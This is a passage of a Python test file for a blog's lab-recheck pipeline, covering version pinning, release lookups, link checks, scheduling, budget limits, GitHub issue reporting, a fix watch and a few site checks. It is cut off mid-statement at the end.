put("verified-labs/any-files/check.sh", "echo compared\n")
check("recheck: versions are read from config and scripts, not from names inside a program's text",
      rc.pins([{"path": "run.py", "content": "image: shop/reports:2.1.0"}]) == [] and len(rc.pins([{"path": "Dockerfile", "content": "image: shop/reports:2.1.0"}])) == 1)
check("recheck: the checked copy's check.sh is used when there is one",
      next(f["content"] for f in rc.lab_files(site, "any-files") if f["path"] == "check.sh") == "echo compared\n")
found = rc.pins(files)
check("recheck: pins the agent, both charts and each image, never a port or a grep",
      rc.versions(found) == {"agent": "2.33.1", "splunk-otel-collector chart": "0.163.1", "keda chart": "2.21.0",
                             "python": "3.12-slim", "maven": "3.9.9-eclipse-temurin-21", "postgres": "16.4-alpine"})
old_found = rc.pins(rc.lab_files(site, "old-alb"))
check("recheck: a chart version set in a variable is pinned where the variable is set, and :latest is not a pin",
      [(p["key"], p["version"], p["line"]) for p in old_found] == [("aws-load-balancer-controller chart", "1.13.0", 0), ("busybox", "1.36.1", 0)])

NEW_SHA = "b" * 64
INDEX = ("apiVersion: v1\nentries:\n  splunk-otel-collector:\n  - version: 0.163.1\n  - dependencies:\n    - name: x\n      version: 9.9.9\n"
         "    version: 0.165.0\n  - version: 0.166.0-rc.1\n  other-chart:\n  - version: 5.0.0\n")
HUB = {"python": ["3.14-slim", "3.13-slim", "3.14-rc-slim", "3.14.1-slim", "4.0-slim"], "maven": ["3.9.11-eclipse-temurin-21",
       "4.0.0-eclipse-temurin-21", "3.9.11-eclipse-temurin-21-alpine"], "postgres": ["17.6-alpine", "16.10-alpine", "16.10-alpine3.22"],
       "busybox": ["1.37.0", "1.36.1", "2.0.0"]}
fetched = []
def fake_fetch(url, headers=None, method="GET", timeout=30):
    fetched.append((method, url))
    if "api.github.com" in url and "releases/latest" in url:
        return 200, url, json.dumps({"tag_name": "v2.34.0", "assets": [{"name": "opentelemetry-javaagent.jar", "digest": f"sha256:{NEW_SHA}"}]}).encode()
    if url.endswith("index.yaml"):
        if "kedacore" in url:
            raise urllib.error.URLError("no route")
        return 200, url, INDEX.encode()
    if "hub.docker.com" in url:
        repo = url.split("/repositories/")[1].split("/")[0]
        return 200, url, json.dumps({"results": [{"name": t} for t in HUB.get(repo, [])], "next": None}).encode()
    if "public.ecr.aws/token" in url:
        return 200, url, b'{"token": "anon"}'
    if "public.ecr.aws/v2/" in url:
        return 200, url, b""
    raise AssertionError("unexpected fetch " + url)
real_fetch = rc.fetch; rc.fetch = fake_fetch
changes, missed = rc.newest(found)
check("recheck: newest agent with its checksum, newest stable chart, same-shape same-major images",
      changes == {"agent": {"old": "2.33.1", "new": "2.34.0", "sha256": NEW_SHA}, "splunk-otel-collector chart": {"old": "0.163.1", "new": "0.165.0"},
                  "python": {"old": "3.12-slim", "new": "3.14-slim"}, "maven": {"old": "3.9.9-eclipse-temurin-21", "new": "3.9.11-eclipse-temurin-21"},
                  "postgres": {"old": "16.4-alpine", "new": "16.10-alpine"}})
check("recheck: a lookup that fails keeps the article's version and is reported", missed == ["keda chart"])
old_changes, _ = rc.newest(old_found)
check("recheck: an ECR mirror image is looked up on Docker Hub and confirmed on ECR",
      old_changes.get("busybox", {}).get("new") == "1.37.0" and any("public.ecr.aws/v2/docker/library/busybox/manifests/1.37.0" in u for _, u in fetched))
new_files = {f["path"]: f["content"] for f in rc.apply(files, found, changes)}
check("recheck: the newest set swaps the agent URL and its checksum",
      "/download/v2.34.0/" in new_files["k8s/00-build.yaml"] and NEW_SHA in new_files["k8s/00-build.yaml"] and OLD_SHA not in new_files["k8s/00-build.yaml"])
check("recheck: only the changed chart's line moves, and images change everywhere",
      "--version 0.165.0" in new_files["reproduce.sh"] and "--version 2.21.0" in new_files["reproduce.sh"]
      and new_files["k8s/10-app.yaml"].count("maven:3.9.11-eclipse-temurin-21") == 2 and "postgres:16.10-alpine" in new_files["k8s/10-app.yaml"]
      and new_files["check.sh"] == "IMAGE=$(grep -m1 -oE 'maven:[^ ]+' k8s/10-app.yaml)\ndocker run postgres:5432\n")
old_new = {f["path"]: f["content"] for f in rc.apply(rc.lab_files(site, "old-alb"), old_found, {"aws-load-balancer-controller chart": {"old": "1.13.0", "new": "1.14.0"}})}
check("recheck: a variable's default version is changed where it is set", old_new["fix.sh"].startswith('LBC_CHART_VERSION="${LBC_CHART_VERSION:-1.14.0}"'))
fetched.clear()
planned = rc.plan(site)
check("recheck: the free matrix runs a lab twice only when a newer version exists, and skips labs with no check.sh",
      rc.matrix(planned) == [{"slug": "java-agent", "set": "article"}, {"slug": "java-agent", "set": "newest"}])
same = [{**planned[1], "changes": {}}]
check("recheck: no newer release means one run", rc.matrix(same) == [{"slug": "java-agent", "set": "article"}])
out_dir = pathlib.Path(tempfile.mkdtemp())
rc.prepare(site, planned[1], "newest", out_dir / "w")
check("recheck: prepare writes the newest lab, executable, with no evidence or providers.tf",
      "v2.34.0" in (out_dir / "w/k8s/00-build.yaml").read_text() and os.access(out_dir / "w/check.sh", os.X_OK)
      and not (out_dir / "w/providers.tf").exists() and not (out_dir / "w/evidence").exists())
rc.fetch = real_fetch

log = "== No agent\nok\n== With the agent, printing what it exports\nspans in one request: 1\nERROR exporter refused\nCHECK FAILED: too little telemetry\n"
o = rc.outcome("java-agent", "newest", "failure", log)
check("recheck: a failed check names its step and the lines that say why",
      o["step"] == "With the agent, printing what it exports" and "CHECK FAILED: too little telemetry" in o["errors"] and "ERROR exporter refused" in o["errors"])
check("recheck: a pass carries no error text", rc.outcome("x", "article", "success", log) == {"slug": "x", "set": "article", "passed": True, "step": "", "errors": []})
def verdict(result, text): return rc.outcome("x", "article", result, text)["passed"]
check("recheck: a missing key is not a failure, unless the check itself failed",
      verdict("failure", "pulling\ncannot run here: set GH_TOKEN\n") is None and verdict("failure", "cannot run here: x\nCHECK FAILED: no spans\n") is False)
check("recheck: a refused download is not a failure, a file that no longer exists is",
      verdict("failure", "[ERROR] Could not transfer artifact a:b:pom:1 from central") is None and verdict("failure", "curl: (22) The requested URL returned error: 503") is False
      and verdict("failure", "Could not find artifact a:b:pom:1") is False and verdict("failure", "curl: (22) The requested URL returned error: 404") is False
      and verdict("failure", "429 Too Many Requests\nCHECK FAILED: no spans") is False)
check("recheck: a check that was stopped has no verdict", verdict("cancelled", "half a log") is None and verdict("", "") is None)

import subprocess as _sp
def twice(script, limit="20s"):
    d = pathlib.Path(tempfile.mkdtemp()); (d / "work").mkdir(); (d / "work/check.sh").write_text(script)
    env = {k: v for k, v in os.environ.items() if k != "CI"}          # CI would clear this machine's containers
    done = _sp.run(["bash", os.path.abspath(os.path.join(os.path.dirname(rc.__file__), "recheck_run.sh")), str(d / "work"), str(d / "check.log")], env={**env, "RETRY_WAIT": "0", "LIMIT": limit, "D": str(d)}, capture_output=True, text=True)
    return done.returncode, (d / "check.log").read_text(), (d / "tries").read_text().count("x") if (d / "tries").exists() else 0
T = 'echo x >> "$D/tries"\n'
check("recheck run: a check that passes the second time passes, from a clean copy of the lab",
      twice(T + 'test ! -e left || exit 9\ntouch left\n[ "$(wc -l < "$D/tries")" = 2 ] || { echo CHECK FAILED; exit 1; }\necho fine\n') == (0, "fine\n", 2))
check("recheck run: two failures are a failure", (lambda r: r[0] != 0 and r[2] == 2 and "CHECK FAILED" in r[1])(twice(T + "echo CHECK FAILED; exit 1\n")))
check("recheck run: a missing key is not tried again", (lambda r: r[0] != 0 and r[2] == 1)(twice(T + "echo 'cannot run here: set KEY'; exit 1\n")))
slow = twice(T + "sleep 30\n", "1s")
check("recheck run: a check that never ends has no verdict", slow[0] != 0 and slow[2] == 1 and verdict("failure", slow[1]) is None)
check("recheck: cited links leave out code, inline code and the site itself",
      rc.cited_links((site / "content/abhimanyu/articles/java-agent.md").read_text()) == ["https://docs.example.com/a", "https://spec.example.org/b"])
def status_fetch(codes):
    def f(url, headers=None, method="GET", timeout=30):
        code = codes[(url, method)]
        if code >= 400:
            raise urllib.error.HTTPError(url, code, "x", {}, None)
        return code, url, b""
    return f
rc.fetch = status_fetch({("https://a", "HEAD"): 200, ("https://b", "HEAD"): 405, ("https://b", "GET"): 200,
                         ("https://c", "HEAD"): 403, ("https://c", "GET"): 403, ("https://d", "HEAD"): 404, ("https://d", "GET"): 404,
                         ("https://e", "HEAD"): 503, ("https://e", "GET"): 503})
check("recheck: a server that is down doesn't make a link broken (16 Dec 2026: docs.splunk.com answered 503)", rc.link_status("https://e", pause=0) == "blocked")
check("recheck: links answer ok, ok after a refused HEAD, blocked for robots, broken only after two tries",
      [rc.link_status(u, pause=0) for u in ("https://a", "https://b", "https://c", "https://d")] == ["ok", "ok", "blocked", "broken: HTTP 404"])
rc.fetch = real_fetch

labs8 = [{"slug": f"lab{i}"} for i in range(8)]
runs = [rc.EPOCH + datetime.timedelta(days=7 * w + d) for w in range(13) for d in rc.RUN_DAYS]
picks = [rc.due(labs8, day) for day in runs]
check("recheck: over one 13-week quarter each of 8 labs runs once on AWS, at most two a week",
      sorted(a["slug"] for a in picks if a) == [f"lab{i}" for i in range(8)] and picks.count(None) == 18)
check("recheck: the Wednesday and Saturday runs pick different labs",
      [rc.due(labs8, rc.EPOCH + datetime.timedelta(days=d))["slug"] for d in rc.RUN_DAYS] == ["lab0", "lab1"])
check("recheck: the same lab comes back a quarter later", rc.due(labs8, rc.EPOCH + datetime.timedelta(days=7 * 13 + 2))["slug"] == "lab0")
labs26 = [{"slug": f"lab{i}"} for i in range(26)]
check("recheck: 26 labs each run once a quarter",
      sorted(rc.due(labs26, day)["slug"] for day in runs) == sorted(f"lab{i}" for i in range(26)))
labs30 = [{"slug": f"lab{i}"} for i in range(30)]
check("recheck: past 26 labs, labs sharing a run take turns",
      [rc.due(labs30, rc.EPOCH + datetime.timedelta(days=7 * w))["slug"] for w in (0, 13, 26)] == ["lab0", "lab26", "lab0"])
check("recheck: the schedule lists only Wednesday and Saturday runs",
      all(datetime.date.fromisoformat(d).weekday() in rc.RUN_DAYS for _, d in rc.schedule(labs8)) and len(rc.schedule(labs8)) == 8)
check("recheck: a lab asked for by name, and nothing for an unknown name",
      rc.due(labs8, rc.EPOCH, "lab5")["slug"] == "lab5" and rc.due(labs8, rc.EPOCH, "nope") is None)

import budget
real_spent, real_limit = budget.spent, budget.limit
budget.spent, budget.limit = (lambda m=None: (49.5, {})), (lambda m=None: 50)
ok_, msg = rc.budget_room()
check("recheck: the paid run stops when it would pass the monthly budget, and says so", not ok_ and "$49.50 of the $50.00" in msg and "Nothing was started" in msg)
budget.spent = lambda m=None: (12.0, {})
check("recheck: the paid run starts when the budget has room", rc.budget_room()[0])
budget.spent = lambda m=None: (_ for _ in ()).throw(RuntimeError("HTTP 500"))
check("recheck: an unreadable budget means no paid run", rc.budget_room()[0] is False)
budget.spent, budget.limit = real_spent, real_limit

# report: public results on the analytics branch, private failures in team-admin
import importlib; importlib.reload(analytics)       # earlier tests leave its file functions stubbed
store, admin_calls, issues = {}, [], []
def fake_gh(m, u, b=None, h=None, timeout=30):
    path = u.split("api.github.com")[1]
    if m == "GET" and "/git/ref/heads/analytics" in path: return {"object": {"sha": "x"}}
    if m == "GET" and "/contents/analytics/rechecks.json" in path:
        if "rechecks" not in store: raise RuntimeError("HTTP 404")
        return {"content": _b64.b64encode(store["rechecks"].encode()).decode(), "sha": "s1"}
    if m == "PUT" and path.endswith("/contents/analytics/rechecks.json"):
        assert b["branch"] == "analytics"; store["rechecks"] = _b64.b64decode(b["content"]).decode(); return {}
    raise AssertionError(f"unexpected {m} {path}")
def fake_admin(m, url, body):
    path = url.split(f"/repos/{rc.ADMIN_REPO}/")[1]
    admin_calls.append((m, path, body))
    if path == "labels/recheck": return 200, url, b'{"name": "recheck"}'
    if m == "GET" and path.startswith("issues?"): return 200, url, json.dumps(issues).encode()
    if m == "POST" and path == "issues":
        issues.append({"number": 7, "title": body["title"]}); return 201, url, b'{"number": 7}'
    if m == "POST" and path.endswith("/comments"): return 201, url, b"{}"
    raise AssertionError(f"unexpected admin {m} {path}")
r._send, rc.admin_send = fake_gh, fake_admin
os.environ["ADMIN_TOKEN"] = "admin-test"
RUN = "https://github.com/Abhimanyu9988/Abhimanyu9988.github.io/actions/runs/42"
results = [{"slug": "java-agent", "set": "article", "passed": True, "step": "", "errors": []},
           {"slug": "java-agent", "set": "newest", "passed": False, "step": "With the agent",
            "errors": ["CHECK FAILED: see @someone and #12 in github.com/x/y/issues/3"]}]
link_res = {"java-agent": {"checked": 2, "broken": {"https://docs.example.com/a": "HTTP 404"}, "blocked": []},
            "old-alb": {"checked": 0, "broken": {}, "blocked": []}}
counts = rc.report("free", planned, results, link_res, RUN, "2026-11-16")
saved = json.loads(store["rechecks"])
free = saved["articles"]["java-agent"]["free"]
check("recheck report: public record has the date, run link, both version sets and pass or fail",
      free["date"] == "2026-11-16" and free["run"] == RUN and [(x["set"], x["passed"]) for x in free["results"]] == [("article", True), ("newest", False)]
      and free["results"][1]["versions"]["agent"] == "2.34.0" and free["links"] == {"checked": 2, "broken": 1})
check("recheck report: nothing from the lab's output reaches the public file", "CHECK FAILED" not in store["rechecks"] and "someone" not in store["rechecks"])
check("recheck report: a lab with only the paid recheck still gets its link check", saved["articles"]["old-alb"]["free"]["results"] == [])
new_issue = next(b for m, p_, b in admin_calls if m == "POST" and p_ == "issues")
check("recheck report: a failure opens one private issue, assigned to Abhi and labelled",
      sum(1 for m, p_, b in admin_calls if m == "POST" and p_ == "issues") == 1 and new_issue["assignees"] == ["Abhimanyu9988"]
      and new_issue["labels"] == ["recheck"] and new_issue["title"] == rc.SUMMARY_TITLE)
body = new_issue["body"]
check("recheck report: the issue names the article, lab, versions that passed and failed, step, errors and run",
      "showmerit.com/abhimanyu/articles/java-agent/" in body and "labs/java-agent" in body and "Passed with the article's versions:** agent 2.33.1" in body
      and "Failed with the newest versions:** agent 2.34.0" in body and "With the agent" in body and "CHECK FAILED" in body and RUN in body
      and "https://docs.example.com/a (HTTP 404)" in body)
check("recheck report: lab output in the issue can't mention or link anyone", "@someone" not in body and "#12" not in body and "github.com/x/y" not in body)
check("recheck report: counts for the verdict", counts == {"passed": 1, "failed": 1, "not_tested": 0, "broken_links": 1, "issues": 1})
admin_calls.clear(); issues.clear()
many = [{**planned[1], "slug": f"lab-{n}", "title": f"Lab {n}", "changes": {}} for n in range(11)]
bad = [{"slug": a["slug"], "set": "article", "passed": False, "step": "s", "errors": ["CHECK FAILED"]} for a in many]
rc.report("free", many, bad, {}, RUN, "2026-11-16")
posts = [b for m, p_, b in admin_calls if m == "POST"]
check("recheck report: 11 failures are one issue, naming all 11", len(posts) == 1 and all(f"- Lab {n}\n" in posts[0]["body"] for n in range(11)))
admin_calls.clear()
unsure = [{"slug": a["slug"], "set": "article", "passed": None, "step": "set GH_TOKEN", "errors": []} for a in many]
counts = rc.report("free", many, unsure, {}, RUN, "2026-12-16")
check("recheck report: labs that weren't tested open nothing and keep their last real result", not admin_calls and counts["not_tested"] == 11 and counts["failed"] == 0
      and json.loads(store["rechecks"])["articles"]["lab-0"]["free"]["date"] == "2026-11-16")
counts = rc.report("free", [planned[1]], [results[1] | {"passed": True}], {}, RUN, "2026-11-16")
died = next((b["body"] for m, p_, b in admin_calls if m == "POST"), "")
check("recheck report: a job that died is not called broken, but the run's issue says it wasn't tested", counts["not_tested"] == 1 and counts["failed"] == 0
      and counts["issues"] == 1 and "**Not tested with the article's versions:**" in died and "without saving a result" in died
      and [x["set"] for x in json.loads(store["rechecks"])["articles"]["java-agent"]["free"]["results"]] == ["newest"])
check("recheck report: an article title can't mention anyone", "@team" not in rc.run_text([({"title": "Ask @team about #12"}, "x")]))
issues[:] = [{"number": 7, "title": rc.SUMMARY_TITLE}]
admin_calls.clear()
rc.report("free", planned, results, {}, RUN, "2026-12-01")
check("recheck report: a repeat failure comments on the open issue instead of opening another",
      not any(m == "POST" and p_ == "issues" for m, p_, b in admin_calls)
      and any(m == "POST" and p_ == "issues/7/comments" and "failed again" in b["body"] for m, p_, b in admin_calls))
admin_calls.clear()
rc.report("free", planned, [{**results[0]}, {**results[1], "passed": True, "errors": [], "step": ""}], {}, RUN, "2026-12-16")
check("recheck report: a pass opens nothing", not any(m == "POST" for m, p_, b in admin_calls)
      and all(x["passed"] for x in json.loads(store["rechecks"])["articles"]["java-agent"]["free"]["results"]))
try: rc.report("free", planned, results, {}, "https://example.com/run", "2026-12-16"); ok_ = False
except SystemExit: ok_ = True
check("recheck report: only a run link of this repo can be saved", ok_)
os.environ.pop("ADMIN_TOKEN")
admin_calls.clear()
rc.report("free", planned, results, {}, RUN, "2026-12-17")
check("recheck report: with no team-admin token the results still save and nothing is filed",
      admin_calls == [] and json.loads(store["rechecks"])["articles"]["java-agent"]["free"]["date"] == "2026-12-17")
os.environ["ADMIN_TOKEN"] = "admin-test"
rd = pathlib.Path(tempfile.mkdtemp())
(rd / "result.json").write_text(json.dumps({"status": "failed", "aws_used": True, "destroyed": True,
                                            "last_failure": {"step": "fix", "output": "installing\nError: chart 0.165.0 needs Kubernetes 1.32\nHERO_RESULT: not_fixed"}}))
aws = rc.aws_result("old-alb", rd / "result.json")
check("recheck aws: a failed run names its step and error", not aws["passed"] and aws["step"] == "fix" and any("needs Kubernetes" in l for l in aws["errors"]))
(rd / "result.json").write_text(json.dumps({"status": "reproduced_and_fixed", "aws_used": True}))
check("recheck aws: only reproduced and fixed counts as working", rc.aws_result("old-alb", rd / "result.json")["passed"])
check("recheck aws: no result file is a failure, not a pass", rc.aws_result("old-alb", rd / "missing.json")["passed"] is False)
aws_plan = [p_ for p_ in planned if p_["slug"] == "old-alb"]
rc.report("aws", aws_plan, [rc.aws_result("old-alb", rd / "result.json")], None, RUN, "2026-11-18")
check("recheck aws: the public record has the newest versions and the run",
      json.loads(store["rechecks"])["articles"]["old-alb"]["aws"] == {"date": "2026-11-18", "run": RUN, "versions": aws_plan[0]["newest"], "passed": True})
spend_puts = []
gh_before = r._send
def spend_gh(m, u, b=None, h=None, timeout=30):
    if m == "PUT" and "/contents/analytics/spend-" in u:
        spend_puts.append(u.rsplit("/", 1)[1]); return {}
    return gh_before(m, u, b, h, timeout)
r._send = spend_gh
(rd / "plan.json").write_text(json.dumps(aws_plan))
env_keep = {k: os.environ.get(k) for k in ("GITHUB_ACTIONS", "GITHUB_WORKFLOW", "GITHUB_JOB", "RUN_URL", "GITHUB_RUN_ID")}
os.environ.update(GITHUB_ACTIONS="true", GITHUB_WORKFLOW="recheck-aws", GITHUB_JOB="report", RUN_URL=RUN, GITHUB_RUN_ID="42")
budget.EXTRA_AWS.clear()
rc.main(["report", "aws", str(rd / "plan.json"), str(rd)])
for k, v in env_keep.items():
    os.environ.pop(k, None) if v is None else os.environ.__setitem__(k, v)
budget.EXTRA_AWS.clear(); r._send = gh_before
check("recheck aws: the report job records the lab's AWS estimate in the monthly spend",
      len(spend_puts) == 1 and spend_puts[0].endswith("-aws_estimate-c100.json"))
try: rc.admin("PATCH", "issues/7", {"state": "closed"}); ok_ = False
except PermissionError: ok_ = True
try: rc.admin("POST", "contents/README.md", {}); ok2 = False
except PermissionError: ok2 = True
check("recheck: team-admin writes are only new issues, comments and the label", ok_ and ok2)
os.environ.pop("ADMIN_TOKEN")

# lab.py --recheck: the published lab runs once, with no model, and is always destroyed
def recheck_sim(files, repro="reproduced", fix="fixed"):
    tmp = tempfile.mkdtemp(); os.chdir(tmp)
    lab.OUT, lab.WORK, lab.GOOD, lab.TFCACHE = pathlib.Path("out"), pathlib.Path("work/lab"), pathlib.Path("work/good"), pathlib.Path("work/.tfcache")
    lab.EVIDENCE.clear(); lab.DRY = False; lab.BUCKET = "b"
    calls = []
    def fake_run(step, cmd, timeout, cwd=None, env=None, record=True, sandbox=False):
        c = " ".join(cmd); calls.append((c, sandbox))
        if "terraform plan" in c: return 0, "planned"
        if "terraform show" in c: return 0, '{"resource_changes": []}'
        if "reproduce.sh" in c: return 0, f"HERO_RESULT: {repro}"
        if "fix.sh" in c: return 0, f"HERO_RESULT: {fix}"
        if "sts" in c: return 0, "300054528837"
        if "list-objects-v2" in c: return 0, "[]"
        if cmd[0] == "aws" and "--output" in cmd: return 0, "{}"
        return 0, ""
    lab.run, lab.s3 = fake_run, (lambda *a: (0, ""))
    llm.claude_json = lambda *a, **k: (_ for _ in ()).throw(AssertionError("a recheck never calls a model"))
    pathlib.Path("lab.json").write_text(json.dumps({"slug": "Old ALB", "summary": "s", "expected": "e", "files": files}))
    lab.recheck("lab.json")
    res = json.loads((lab.OUT / "result.json").read_text())
    os.chdir("/"); shutil.rmtree(tmp)
    return res, calls
good = [{"path": f, "content": "x"} for f in lab.REQUIRED]
res, calls = recheck_sim(good)
check("lab recheck: one attempt, reproduced and fixed, destroyed, short lab id",
      res["status"] == "reproduced_and_fixed" and res["attempts"] == 1 and res["destroyed"] is True and res["lab_id"] == "rc-old-alb-456789"
      and any("terraform destroy" in c for c, _ in calls))
check("lab recheck: every lab script and Terraform command runs in the sandbox",
      all(sb for c, sb in calls if "terraform" in c or c.startswith("bash ")))
res, calls = recheck_sim(good, fix="not_fixed")
check("lab recheck: a fix that no longer works is the result, with no repair", res["status"] == "reproduced_fix_failed" and res["attempts"] == 1
      and res["last_failure"]["step"].startswith("fix") and res["destroyed"] is True)
res, calls = recheck_sim(good + [{"path": "providers.tf", "content": "x"}])
check("lab recheck: a lab that breaks the file rules never touches AWS", res["status"] == "failed" and res["last_failure"]["step"].startswith("validate")
      and not any("terraform" in c or "sts" in c for c, _ in calls))
shutil.rmtree(site); shutil.rmtree(out_dir); shutil.rmtree(rd)
# ---------- Claude plan credit: Claude is paid from the Max plan's credit, only the overflow counts ----------
import budget as _b, datetime as _dt
check("credit: the cycle starts on the credit day", _b.cycle_start(_dt.date(2026, 11, 12)) == "2026-10-29"
      and _b.cycle_start(_dt.date(2026, 11, 29)) == "2026-11-29" and _b.cycle_start(_dt.date(2027, 3, 1)) == "2027-02-28")
_names = ["claude-2026-10-28-1-1-1-draft-c5000.json", "claude-2026-10-29-2-1-1-draft-c6000.json",
          "claude-2026-11-12-3-1-1-radar-c5000.json", "spend-2026-11-4-1-1-draft-c300.json"]
check("credit: only this cycle's Claude files count", _b.claude_used(_names, _dt.date(2026, 11, 12)) == 110.0)
_saved_ledger = list(llm.LEDGER)
llm.LEDGER[:] = [{"who": "claude", "model": "claude-opus-5-5", "in": 1_000_000, "out": 0},
                 {"who": "web_search", "searches": 10},
                 {"who": "chatgpt", "model": "gpt-5.5", "in": 1_000_000, "out": 0}]
check("credit: Claude and its web search are split from per-use models", llm.cost_split() == (4.1, 5.0))
llm.LEDGER[:] = _saved_ledger
_real_gh, _real_cs = r.gh, _b.cycle_start
r.gh = lambda m, p, b=None: [{"name": n} for n in _names]
_b.cycle_start = lambda today=None: "2026-10-29"
_total, _jobs = _b.spent("2026-11")
check("credit: the monthly limit sees per-use spend plus Claude above the credit only",
      _total == 13.0 and _jobs == {"claude_over_credit": 10.0, "draft": 3.0})
r.gh = lambda m, p, b=None: [{"name": "claude-2026-11-12-3-1-1-radar-c5000.json"}, {"name": "spend-2026-11-4-1-1-draft-c300.json"}]
check("credit: Claude inside the credit costs the budget nothing", _b.spent("2026-11")[0] == 3.0)
r.gh = lambda m, p, b=None: [{"name": "claude-2026-11-12-0-0-0-console_backfill-c5007.json"},
                              {"name": "spend-2026-11-4-1-1-draft-c8027.json"}]
_b.cycle_start = lambda today=None: "2026-10-29"
check("credit: Claude the Console showed as already used comes off the month once and counts toward the cycle",
      _b.spent("2026-11")[0] == 30.2 and _b.claude_used(["claude-2026-11-12-0-0-0-console_backfill-c5007.json"],
                                                         _dt.date(2026, 11, 12)) == 50.07)
r.gh, _b.cycle_start = _real_gh, _real_cs
# ---------- fix watch (pipeline/fix_watch.py): follow an upstream fix to a release, then start the recheck ----------
import fix_watch as fw
_JAVA = "open-telemetry/opentelemetry-java-instrumentation"
_INDEX = ("apiVersion: v1\nentries:\n  opentelemetry-collector:\n  - appVersion: 0.140.0\n    version: 0.200.0\n"
          "  opentelemetry-operator:\n  - apiVersion: v2\n    appVersion: 0.166.0\n    dependencies:\n    - name: x\n"
          "      version: 9.9.9\n    version: 0.132.0\n  - apiVersion: v2\n    appVersion: 0.165.0\n    version: 0.131.0\n"
          "  - apiVersion: v2\n    appVersion: 0.167.0-rc.1\n    version: 0.133.0-rc.1\n")
_fw = {"inject": "2.34.0", "compare": {}, "search": [], "merged_at": "2026-11-26T10:00:00Z"}
def _fw_fetch(url, headers=None, method="GET", timeout=30):
    if url.endswith("/index.yaml"):
        return 200, url, _INDEX.encode()
    if url.endswith("/versions.txt"):
        check("fix watch: reads the newest stable chart's operator versions.txt", "/v0.166.0/versions.txt" in url)
        return 200, url, f"# Java\nautoinstrumentation-java={_fw['inject']}\nautoinstrumentation-nodejs=0.1.0\n".encode()
    if "/pulls/21503" in url:
        return 200, url, json.dumps({"merged_at": _fw["merged_at"], "merge_commit_sha": "abc123",
                                     "base": {"ref": "maintenance/v2.x"}}).encode()
    if "/releases?" in url:
        return 200, url, json.dumps([{"tag_name": "v2.34.0", "published_at": "2026-11-20T00:00:00Z"},
                                     {"tag_name": "v2.36.0", "published_at": "2026-12-20T00:00:00Z"},
                                     {"tag_name": "v2.35.0", "published_at": "2026-12-10T00:00:00Z"},
                                     {"tag_name": "v3.0.0-rc.1", "published_at": "2026-12-11T00:00:00Z"}]).encode()
    if "/compare/" in url:
        tag = url.split("/compare/")[1].split("...")[0]
        return 200, url, json.dumps({"status": _fw["compare"].get(tag, "diverged")}).encode()
    if "/search/issues" in url:
        return 200, url, json.dumps({"items": _fw["search"]}).encode()
    raise AssertionError(url)
_real_fetch = rc.fetch; rc.fetch = _fw_fetch
_find = {"article": "trace-java", "date": "2026-11-25", "watch": {"pr": f"https://github.com/{_JAVA}/pull/21503",
                                                                  "via": "opentelemetry-operator"}}
rec, go = fw.check(_find, {})
check("fix watch: merged but in no release yet waits", rec["merged"] and rec["released_in"] is None and not go)
_fw["compare"] = {"v2.35.0": "behind", "v2.36.0": "behind"}
rec, go = fw.check(_find, {})
check("fix watch: the first stable release containing the merge commit, not an RC or an older tag", rec["released_in"] == "2.35.0")
check("fix watch: released, but the operator still injects an older agent, so no recheck", rec["reaches_lab"] is False and not go)
_fw["inject"] = "2.35.0"
rec, go = fw.check(_find, {})
check("fix watch: the newest operator chart injects the fixed agent, so the recheck starts",
      go and rec["newest"] == {"opentelemetry-operator chart": "0.132.0", "agent": "2.35.0"})
rec, go = fw.check(_find, {"trace-java": {"recheck_started": "2026-12-14", "started_for": rec["newest"]}})
check("fix watch: never starts the same recheck twice for the same versions", not go and rec["recheck_started"] == "2026-12-14")
_back = {"article": "trace-java", "date": "2026-11-25", "watch": {"main_pr": f"https://github.com/{_JAVA}/pull/20572",
                                                                  "branch": "maintenance/v2.x"}}
_fw["search"] = [{"number": 99, "title": "unrelated", "body": "nothing"}]
rec, go = fw.check(_back, {})
check("fix watch: no backport PR yet means one is needed, and nothing starts", rec.get("needs_pr", {}).get("branch") == "maintenance/v2.x" and not go)
_fw["search"] = [{"number": 21503, "title": "[maintenance/v2.x] Fix", "body": "Backport of #20572", "pull_request": {"merged_at": "x"}}]
rec, go = fw.check(_back, {})
check("fix watch: finds the backport PR by the main PR's number", rec.get("pr", "").endswith("/pull/21503") and go)
check("fix watch: a passed recheck after the finding stops the watch",
      fw.passed_since({"aws": {"date": "2026-12-15", "passed": True}}, "2026-11-25")
      and not fw.passed_since({"aws": {"date": "2026-11-25", "passed": True}}, "2026-11-25")
      and fw.passed_since({"free": {"date": "2026-12-01", "results": [{"set": "newest", "passed": True}]}}, "2026-11-25"))
rc.fetch = _real_fetch

# The old blog's 404 page: dead github.io links go to ShowMerit, and GoatCounter sees the address that was tried.
_nf = (pathlib.Path(__file__).resolve().parent.parent / "site" / "404.html").read_text()
check("old blog 404: forwards to ShowMerit, to the moved article when the address names one",
      "site.moved_to_showmerit" in _nf and "site.showmerit_articles" in _nf and "location.replace(target)" in _nf)
check("old blog 404: counts the tried address as /404/<path>, not the canonical /404.html",
      '"/404" + location.pathname' in _nf and 'rel="canonical"' not in _nf and "no_onload" in _nf)
check("old blog 404: redirects even if analytics never loads, and asks search engines to drop the address",
      "setTimeout(go, 2000)" in _nf and "s.onerror = go" in _nf and 'content="noindex"' in _nf)

# Reddit worth-it vote (Abhi, 15 Dec 2026): all three must say a Reddit post is worth posting; a failed call blocks.
_real_ask = llm.ask
llm.ask = lambda who, *a, **k: {"approve": who != "gemini", "problem": "too niche", "fix": "pick a bigger finding"}
_w = llm.worth_check("post", "Reddit post (r/aws)")
check("reddit worth check: one model saying no blocks the post",
      set(_w) == set(llm.DOUBLE_CHECK) and not _w["gemini"]["approve"] and _w["chatgpt"]["approve"])
def _boom(*a, **k): raise RuntimeError("down")
llm.ask = _boom
check("reddit worth check: a failed model call is a block, never a pass",
      not any(r["approve"] for r in llm.worth_check("post", "Reddit post").values()))
llm.ask = _real_ask

# Video check (Abhi, 19 Dec 2026): Gemini and ChatGPT hear what Claude can't. Code decides whether they really listened.
import video_check as vc
_log = ("  Duration: 00:00:17.51, start: 0\nsilence_start: 15.6356\nsilence_end: 17.5147 | silence_duration: 1.87\n"
        "max_volume: -7.6 dB")
_real = vc.measure(_log)
check("video check: ffmpeg's log gives the length and the last sound", _real == {"length": 17.5, "peak_db": -7.6, "last_sound": 15.6, "has_sound": True})
_good = {"last_sound_at": 15, "would_mute": False, "problems": [{"must_fix": False}]}
check("video check: a listener passes only if it heard the real ending and nothing must be fixed",
      vc.judge(_good, _real)["ok"] and not vc.judge({**_good, "last_sound_at": 8}, _real)["ok"]
      and not vc.judge({**_good, "would_mute": True}, _real)["ok"] and not vc.judge({**_good, "problems": [{"must_fix": True}]}, _real)["ok"]
